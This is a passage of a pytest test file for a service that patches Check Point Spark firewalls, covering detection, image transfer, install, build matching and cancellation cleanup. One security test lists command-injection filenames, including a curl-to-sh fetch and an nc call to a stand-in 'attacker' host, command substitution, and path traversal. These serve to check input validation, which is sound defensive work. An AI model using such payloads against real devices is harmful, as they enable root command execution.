    cached = store.get_server_state("default", "spark-01")
    assert cached is not None and cached.ping_ok is False
    service._mark_staged("default", "spark-01", "fw1_image.img")
    cached = store.get_server_state("default", "spark-01")
    assert cached is not None and cached.ping_ok is False


def test_detect_rejects_non_spark_host(service: SparkPatchingService) -> None:
    with pytest.raises(InventoryError, match="not a Spark firewall"):
        service.detect("default", "fw-gaia")


def test_detect_preserves_installable_across_refresh(
    service: SparkPatchingService, store: Store, transport: FakeTransport
) -> None:
    """Regression guard: detect() used to build a brand-new ServerStateRow on
    every refresh, silently wiping out whatever a transfer job had staged
    into installable (see submit_transfer / _mark_staged)."""
    service.submit_transfer("default", "spark-01", IMG)
    _run(service)
    assert store.get_server_state("default", "spark-01").installable == [IMG]

    transport.responses["fw ver"] = "This is Check Point's 1550 Appliance R81.10.17 - Build 892"
    service.detect("default", "spark-01")
    cached = store.get_server_state("default", "spark-01")
    assert cached is not None
    assert cached.version == "1550 Appliance R81.10.17 - Build 892"
    assert cached.installable == [IMG]


# -- install filename safety (security) -------------------------------------------
#
# _run_upgrade interpolates the staged path into
# ``upgrade_revert_image.sh <path> upgrade safe`` and sends it to an
# expert-mode (root) pty. Neither the .img suffix test nor the build-number
# regex excludes shell metacharacters, so submit_install must apply the
# package-name allowlist itself. See services/spark_patching.py.


@pytest.mark.parametrize(
    "payload",
    [
        "x;curl http://attacker/p|sh;_1.img",
        "a$(id)_1.img",
        "a`id`_1.img",
        "a b_1.img",
        "../../etc/passwd_1.img",
        "x|nc attacker 1234_1.img",
    ],
)
def test_submit_install_rejects_shell_metacharacters_in_filename(
    service: SparkPatchingService, transport: FakeTransport, payload: str
) -> None:
    """Each payload satisfies both the .img suffix check and the trailing
    build-number regex — the allowlist is the only thing standing between
    them and a root shell."""
    with pytest.raises(PackageError, match="unsafe package filename"):
        service.submit_install("default", "spark-01", payload, confirmed=True)
    assert transport.interactive_shells == []  # never connected


def test_install_command_is_shell_quoted_at_the_sink(
    service: SparkPatchingService, store: Store, transport: FakeTransport
) -> None:
    """Defence in depth: even with a validated name, the sink quotes."""
    job = service.submit_install("default", "spark-01", IMG, confirmed=True)
    _run(service)
    assert store.get_job(job.id) is not None
    sent = [line for sh in transport.interactive_shells for line in sh.sent]
    upgrade = [line for line in sent if "upgrade_revert_image.sh" in line]
    assert upgrade, f"no upgrade command issued; sent={sent!r}"
    assert shlex.split(upgrade[0])[1] == f"/storage/{IMG}"


# -- build confirmation uses all available precision (M4) --------------------------
#
# `fw ver` renders a truncated form of the id in the .img filename, so the two
# can only be compared on their overlap — but the overlap is however many digits
# fw ver actually gave us, not a fixed three. Three digits alone left a 1-in-1000
# chance of confirming a device that never took the upgrade.


def test_builds_match_on_the_full_common_suffix() -> None:
    assert builds_match("996004936", "936")  # what this device actually reports
    assert builds_match("996004936", "004936")  # more digits -> still a match
    assert builds_match("996004936", "996004936")


def test_builds_differing_beyond_the_last_three_digits_are_rejected() -> None:
    """The point of the change: fw ver reporting "004935" against an image
    "...004936" shares its last three digits, so a fixed 3-digit compare would
    have confirmed a device that never took the upgrade."""
    assert not builds_match("996004936", "004935")
    assert not builds_match("996004936", "111000935")


def test_builds_refuse_to_confirm_on_too_little_overlap() -> None:
    """A one- or two-digit overlap is not evidence of anything."""
    assert not builds_match("996004936", "36")
    assert not builds_match("996004936", "6")


@pytest.mark.parametrize(
    ("after", "status"),
    [("NAT-T  5", JobStatus.SUCCEEDED), ("NAT-T  4", JobStatus.SUCCEEDED_WARN)],
)
def test_spark_install_compares_flight_checks(
    service: SparkPatchingService,
    store: Store,
    transport: FakeTransport,
    after: str,
    status: JobStatus,
) -> None:
    before = "(5) Site-to-Site tunnels are up:\nIPSEC  0\nNAT-T  5"
    transport.responses["vpn tu tlist"] = [before, before.replace("NAT-T  5", after)]
    service._flight_settle_timeout = 0
    job = service.submit_install(
        "default", "spark-01", IMG, confirmed=True, flight_checks=["vpn_tunnels"]
    )
    _run(service)
    finished = store.get_job(job.id)
    assert finished.status is status, finished.error
    assert sum("vpn tu tlist" in c for c in transport.commands) == 2


def _cancel_mid_copy(transport: FakeTransport, store: Store, job_id: str) -> None:
    real_put = transport.put_scp

    def put_scp(local_path: str, remote_path: str, *, progress=None) -> int:  # type: ignore[no-untyped-def]
        store.request_cancel(job_id)  # the operator clicks Cancel mid-copy
        return real_put(local_path, remote_path, progress=progress)

    transport.put_scp = put_scp  # type: ignore[method-assign]


def test_transfer_cancelled_mid_copy_cleans_up_the_device(
    service: SparkPatchingService, store: Store, transport: FakeTransport
) -> None:
    # An earlier copy of the same image is on the list; this one overwrites it.
    service._mark_staged("default", "spark-01", IMG)
    job = service.submit_transfer("default", "spark-01", IMG)
    _cancel_mid_copy(transport, store, job.id)
    _run(service)

    assert store.get_job(job.id).status is JobStatus.CANCELLED
    assert f"rm -f /storage/{IMG}" in transport.bash_commands
    assert "bashUser off" in transport.interactive_shells[-1].sent
    assert store.get_server_state("default", "spark-01").installable == []
    messages = " | ".join(e.message for e in store.events(job.id))
    assert "cancelled during the file copy" in messages
    assert "removed the partial copy" in messages


def test_cancelled_transfer_leaves_bash_user_on_if_it_was_already(
    service: SparkPatchingService, store: Store, transport: FakeTransport
) -> None:
    transport.expert_already_expert = True
    job = service.submit_transfer("default", "spark-01", IMG)
    _cancel_mid_copy(transport, store, job.id)
    _run(service)
    assert store.get_job(job.id).status is JobStatus.CANCELLED
    assert not any("bashUser off" in shell.sent for shell in transport.interactive_shells)


def test_failed_transfer_reports_its_own_error_when_bash_user_cannot_be_restored(
    service: SparkPatchingService, store: Store, transport: FakeTransport
) -> None:
    def put_scp(local_path: str, remote_path: str, *, progress=None) -> int:  # type: ignore[no-untyped-def]
        transport.expert_drop_on = "bashUser off"
        raise TransportError("SCP upload failed: connection reset")

    transport.put_scp = put_scp  # type: ignore[method-assign]
    job = service.submit_transfer("default", "spark-01", IMG)
    _run(service)
    finished = store.get_job(job.id)
    assert finished.status is JobStatus.FAILED
    assert "connection reset" in (finished.error or "")
    assert f"rm -f /storage/{IMG}" in transport.bash_commands
    assert any("could not turn bashUser back off" in e.message for e in store.events(job.id))
